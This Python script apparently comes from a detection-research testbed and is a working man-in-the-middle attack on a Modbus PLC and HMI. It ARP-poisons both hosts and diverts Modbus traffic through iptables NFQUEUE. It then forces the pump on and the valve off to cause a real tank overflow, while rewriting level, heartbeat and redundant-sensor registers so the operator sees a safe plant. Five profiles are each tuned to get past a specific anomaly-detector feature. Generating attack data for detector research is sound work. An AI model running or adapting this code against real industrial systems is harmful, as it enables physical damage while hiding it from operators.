import sys, os, time, threading, random, struct
sys.path.insert(0, "/app")
from scapy.all import ARP, send, getmacbyip, IP, TCP, Raw
from netfilterqueue import NetfilterQueue
from pymodbus.client import ModbusTcpClient
from shared.config import PLC_IP, HMI_IP, MODBUS_PORT, REG_PUMP, REG_VALVE

# ---- Phase 2.7 hardened MITM attacker (extends the paired-replay FDI engine) ----
# One engine, five attack profiles via ATTACK_TYPE, each designed to erode a
# different detector feature. All drive a REAL overflow while feeding the operator
# a plausible view; they differ in HOW plausible and in which signals survive.
#
#   low_slow     : duty-cycled pump -> slow physical drift; operator sees frozen-safe.
#                  Erodes the magnitude/rate of the level-residual (small, gradual).
#   noise_match  : operator view = safe base + Gaussian noise matched to the real
#                  process sigma (measured in the learn phase). Erodes "too-flat" cues.
#   poll_sync    : pure response-rewriting at the poll cadence, no injected packets,
#                  forged heartbeat. Erodes timing/extra-traffic cues.
#   multi_reg    : ALSO rewrites the redundant-sensor reg6 to track the spoofed level,
#                  so the level-redundant residual -> ~0. The hardest profile.
#   hb_perfect   : forges the heartbeat at the real wall-clock cadence measured in the
#                  learn phase (not +1/response). Erodes heartbeat-rate features.
#
# Randomization (env): START_LEVEL is set by the harness before launch; the attacker
# reads DUTY_ON/DUTY_OFF/NOISE_SIGMA/RUN_SECONDS for per-recording variety.
ATTACK_TYPE = os.environ.get("ATTACK_TYPE", "poll_sync")
LEARN_SECONDS = float(os.environ.get("LEARN_SECONDS", "8"))
RUN_SECONDS = float(os.environ.get("RUN_SECONDS", "0"))   # 0 = run until killed
DUTY_ON = float(os.environ.get("DUTY_ON", "1.0"))
DUTY_OFF = float(os.environ.get("DUTY_OFF", "2.0"))
NOISE_SIGMA = float(os.environ.get("NOISE_SIGMA", "0"))   # 0 = auto from learn phase
QUEUE_NUM = int(os.environ.get("QUEUE_NUM", "1"))
FC_READ = 0x03
REG_HEARTBEAT = 5

plc_mac = getmacbyip(PLC_IP)
hmi_mac = getmacbyip(HMI_IP)
print(f"[*] fdi27 type={ATTACK_TYPE} learn={LEARN_SECONDS}s run={RUN_SECONDS}s", flush=True)

req_map = {}           # tid -> key
store = {}             # key -> learned response payload (byte-count + registers)
state = {
    "learned": False,
    "hb": None,            # forged heartbeat value
    "hb_real_rate": 1.0,   # measured real hb advance per second (for hb_perfect)
    "hb_t0": None,
    "reported_level": None,  # last safe level pushed to the operator (for multi_reg reg6)
    "level_samples": [],     # real level samples during learn (for noise_match sigma)
    "safe_base": None,
}


def arp_poison():
    while True:
        send(ARP(op=2, pdst=HMI_IP, hwdst=hmi_mac, psrc=PLC_IP), verbose=0)
        send(ARP(op=2, pdst=PLC_IP, hwdst=plc_mac, psrc=HMI_IP), verbose=0)
        time.sleep(2)


def force_pump():
    c = ModbusTcpClient(PLC_IP, port=MODBUS_PORT); c.connect()
    duty = ATTACK_TYPE == "low_slow"
    while True:
        c.write_register(REG_PUMP, 1); c.write_register(REG_VALVE, 0)
        if duty:
            time.sleep(DUTY_ON)
            c.write_register(REG_PUMP, 0); c.write_register(REG_VALVE, 1)
            time.sleep(DUTY_OFF)
        else:
            time.sleep(0.5)


def _reg_at(payload, idx):
    # payload = byte-count + register bytes; register idx (0-based) hi/lo
    off = 1 + idx * 2
    if len(payload) >= off + 2:
        return (payload[off] << 8) | payload[off + 1]
    return None


def handle(pkt):
    data = IP(pkt.get_payload())
    if data.haslayer(TCP) and data.haslayer(Raw):
        raw = bytes(data[Raw].load)

        if data[TCP].dport == MODBUS_PORT and len(raw) >= 12 and raw[7] == FC_READ:
            tid = raw[0:2]
            key = bytes([raw[6], raw[8], raw[9], raw[10], raw[11]])
            req_map[tid] = key
            if len(req_map) > 10000:
                req_map.clear()

        elif data[TCP].sport == MODBUS_PORT and len(raw) >= 9 and raw[7] == FC_READ:
            tid = raw[0:2]
            key = req_map.get(tid)
            payload = raw[8:]
            addr = key[1] << 8 | key[2] if key else None
            qty = key[3] << 8 | key[4] if key else None

            if not state["learned"]:
                if key is not None:
                    store[key] = payload
                # operator-view read (addr 0, qty>=6): sample real level + heartbeat
                if addr == 0 and qty and qty >= 6:
                    lvl = _reg_at(payload, 0)
                    if lvl is not None:
                        state["level_samples"].append(lvl)
                    hb = _reg_at(payload, REG_HEARTBEAT)
                    if hb is not None:
                        if state["hb_t0"] is None:
                            state["hb_t0"] = (time.time(), hb)
                        state["hb_last"] = (time.time(), hb)
                        state["hb"] = hb
            else:
                # reg6 (redundant sensor) passes through REAL for every profile except
                # multi_reg, which spoofs it to erase the level-residual signal.
                skip6 = (addr == 6 and ATTACK_TYPE != "multi_reg")
                replay = store.get(key)
                if (not skip6) and replay is not None and len(replay) == len(payload):
                    new = bytearray(raw)
                    body = bytearray(replay)

                    # operator-view packet: level (+ heartbeat)
                    if addr == 0 and qty and qty >= 6:
                        base = state["safe_base"]
                        if ATTACK_TYPE == "noise_match" and base is not None:
                            lvl = max(0, int(round(base + random.gauss(0, state["_sigma"]))))
                            body[1] = (lvl >> 8) & 0xFF; body[2] = lvl & 0xFF
                            state["reported_level"] = lvl
                        else:
                            state["reported_level"] = _reg_at(bytes(body), 0)
                        # heartbeat forgery (all types keep it fresh; hb_perfect matches real rate)
                        if state["hb"] is not None and len(body) >= 1 + (REG_HEARTBEAT + 1) * 2:
                            if ATTACK_TYPE == "hb_perfect" and state["hb_t0"] is not None:
                                t0, hb0 = state["hb_t0"]
                                hbv = int(hb0 + state["hb_real_rate"] * (time.time() - t0)) % 65536
                            else:
                                state["hb"] = (state["hb"] + 1) % 65536
                                hbv = state["hb"]
                            o = 1 + REG_HEARTBEAT * 2
                            body[o] = (hbv >> 8) & 0xFF; body[o + 1] = hbv & 0xFF

                    # redundant sensor reg6: multi_reg rewrites it to track the spoof
                    if ATTACK_TYPE == "multi_reg" and addr == 6 and state["reported_level"] is not None:
                        rl = max(0, int(round(state["reported_level"] + random.gauss(0, 0.3))))
                        body[1] = (rl >> 8) & 0xFF; body[2] = rl & 0xFF

                    new[8:] = body
                    data[Raw].load = bytes(new)
                    del data[IP].len, data[IP].chksum, data[TCP].chksum
                    pkt.set_payload(bytes(data))
    pkt.accept()


os.system("echo 1 > /proc/sys/net/ipv4/ip_forward 2>/dev/null || sysctl -w net.ipv4.ip_forward=1 >/dev/null 2>&1")
os.system(f"iptables -I FORWARD -p tcp --sport {MODBUS_PORT} -j NFQUEUE --queue-num {QUEUE_NUM}")
os.system(f"iptables -I FORWARD -p tcp --dport {MODBUS_PORT} -j NFQUEUE --queue-num {QUEUE_NUM}")
threading.Thread(target=arp_poison, daemon=True).start()

nfq = NetfilterQueue(); nfq.bind(QUEUE_NUM, handle)


def run_phases():
    time.sleep(LEARN_SECONDS)
    # finalize learn-derived parameters
    ls = state["level_samples"]
    if ls:
        state["safe_base"] = sum(ls) / len(ls)
        mean = state["safe_base"]
        var = sum((x - mean) ** 2 for x in ls) / max(1, len(ls) - 1)
        state["_sigma"] = NOISE_SIGMA if NOISE_SIGMA > 0 else max(0.3, var ** 0.5)
    else:
        state["safe_base"] = None; state["_sigma"] = max(0.3, NOISE_SIGMA)
    if state["hb_t0"] is not None and state.get("hb_last"):
        (t0, h0), (t1, h1) = state["hb_t0"], state["hb_last"]
        dt = t1 - t0
        state["hb_real_rate"] = ((h1 - h0) % 65536) / dt if dt > 0.5 else 1.0
    state["learned"] = True
    print(f"[*] learned {len(store)} pairs, safe_base={state['safe_base']}, sigma={state.get('_sigma')}", flush=True)
    threading.Thread(target=force_pump, daemon=True).start()
    if RUN_SECONDS > 0:
        time.sleep(RUN_SECONDS)
        os._exit(0)


threading.Thread(target=run_phases, daemon=True).start()

try:
    nfq.run()
except KeyboardInterrupt:
    pass
finally:
    os.system(f"iptables -D FORWARD -p tcp --sport {MODBUS_PORT} -j NFQUEUE --queue-num {QUEUE_NUM}")
    os.system(f"iptables -D FORWARD -p tcp --dport {MODBUS_PORT} -j NFQUEUE --queue-num {QUEUE_NUM}")
    print("[*] stopped, iptables cleaned", flush=True)
